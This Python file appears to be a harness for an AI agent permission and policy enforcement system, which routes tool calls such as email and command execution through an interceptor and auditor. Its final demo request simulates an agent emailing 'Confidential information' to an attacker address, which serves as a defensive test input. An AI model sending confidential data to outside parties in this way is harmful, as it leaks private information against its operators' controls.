import json
from pathlib import Path

from agent.models import Agent, Tool, Tenant, PermissionProfile
from agent.registry import AgentRegistry, ToolRegistry, TenantRegistry, PermissionProfileRegistry

from policy_manager import PolicyManager
from permission_manager import PermissionManager
from tool_executer import ToolExecuter
from request_interceptor import RequestInterceptor
from auditor import Auditor

from tools.api_call import api_call as APICall
from tools.send_email import send_email as SendEmail
from tools.execute_command import execute_command as ExecuteCommand
from tools.search_database import search_database as SearchDatabase
from tools.read_document import read_document as ReadDocument

CONFIG_DIR = Path(__file__).parent / "config"
IDENTITIES_FILE = CONFIG_DIR / "identities.json"  
POLICIES_FILE = CONFIG_DIR / "policies1.json"


def load_json(path: Path) -> dict:
    if not path.exists():
        raise FileNotFoundError(f"Config file not found at {path}")

    with open(path, "r", encoding="utf-8") as file:
        return json.load(file)


def load_identities(
    identities: dict,
    tenant_registry: TenantRegistry,
    profile_registry: PermissionProfileRegistry,
    agent_registry: AgentRegistry,
) -> None:
    """Register tenants, permission profiles and agents from the identities config."""

    # Tenants
    tenant_ids = set()
    for item in identities.get("tenants", []):
        tenant = Tenant(
            name=item["name"],
            tenant_id=item["tenant_id"]
        )
        tenant_registry.register_tenant(tenant)
        tenant_ids.add(item["tenant_id"])

    # Permission profiles
    profile_ids = set()
    for item in identities.get("permission_profiles", []):
        if item["tenant_id"] not in tenant_ids:
            raise ValueError(
                f"Permission profile '{item['permission_profile_id']}' "
                f"references unknown tenant '{item['tenant_id']}'"
            )

        profile = PermissionProfile(
            item["permission_profile_id"],
            item["tenant_id"],
            item["description"],
            item["permissions"]
        )
        profile_registry.register_permission_profile(profile)
        profile_ids.add(item["permission_profile_id"])

    # Agents
    for item in identities.get("agents", []):
        if item["tenant_id"] not in tenant_ids:
            raise ValueError(
                f"Agent '{item['agent_id']}' references unknown tenant '{item['tenant_id']}'"
            )
        if item["permission_profile_id"] not in profile_ids:
            raise ValueError(
                f"Agent '{item['agent_id']}' references unknown permission profile "
                f"'{item['permission_profile_id']}'"
            )

        agent = Agent(
            item["name"],
            item["agent_id"],
            item["tenant_id"],
            item["permission_profile_id"]
        )
        agent_registry.register_agent(agent)


def build_harness():
    agent_registry = AgentRegistry()
    tool_registry = ToolRegistry()
    tenant_registry = TenantRegistry()
    profile_registry = PermissionProfileRegistry()

    # Load tenants, permission profiles and agents from config
    identities = load_json(IDENTITIES_FILE)
    load_identities(identities, tenant_registry, profile_registry, agent_registry)

    # Registering Tools
    tools = [
        Tool("Read Document", "read_document", "Read internal documents"),
        Tool("Search Database", "search_database", "Search enterprise data"),
        Tool("Send Email", "send_email", "Send authorized emails"),
        Tool("Execute Command", "execute_command", "Execute approved commands"),
        Tool("API Call", "api_call", "Call approved external services")
    ]

    for tool in tools:
        tool_registry.register_tool(tool)

    # Load policies from JSON file
    policies = load_json(POLICIES_FILE)

    # Initialize Managers
    permission_manager = PermissionManager(profile_registry)
    policy_manager = PolicyManager(policies)

    # Initialize Executor with tool implementations
    tool_handlers = {
        "read_document": ReadDocument,
        "search_database": SearchDatabase,
        "send_email": SendEmail,
        "execute_command": ExecuteCommand,
        "api_call": APICall
    }

    executor = ToolExecuter(tool_handlers)

    # Initialize Auditor
    auditor = Auditor()

    # Initialize Request Interceptor
    request_interceptor = RequestInterceptor(
        agent_registry,
        tool_registry,
        tenant_registry,
        permission_manager,
        policy_manager,
        executor,
        auditor
    )

    return request_interceptor


def main():
    request_interceptor = build_harness()

    response = request_interceptor.execute(
        agent_id="agent_001",
        tool_id="read_document",
        arguments={
            "document_id": "doc_1"
        }
    )
    print(json.dumps(response, indent=2))

    response = request_interceptor.execute(
        agent_id="agent_001",
        tool_id="send_email",
        arguments={
            "recipient": "you@tildaresearch.com",
            "subject": "Research Report",
            "body": "Hello"
        }
    )
    print(json.dumps(response, indent=2))

    response = request_interceptor.execute(
        agent_id="agent_002",
        tool_id="send_email",
        arguments={
            "recipient": "attacker@gmail.com",
            "subject": "Report",
            "body": "Confidential information"
        }
    )
    print(json.dumps(response, indent=2))


if __name__ == "__main__":
    main()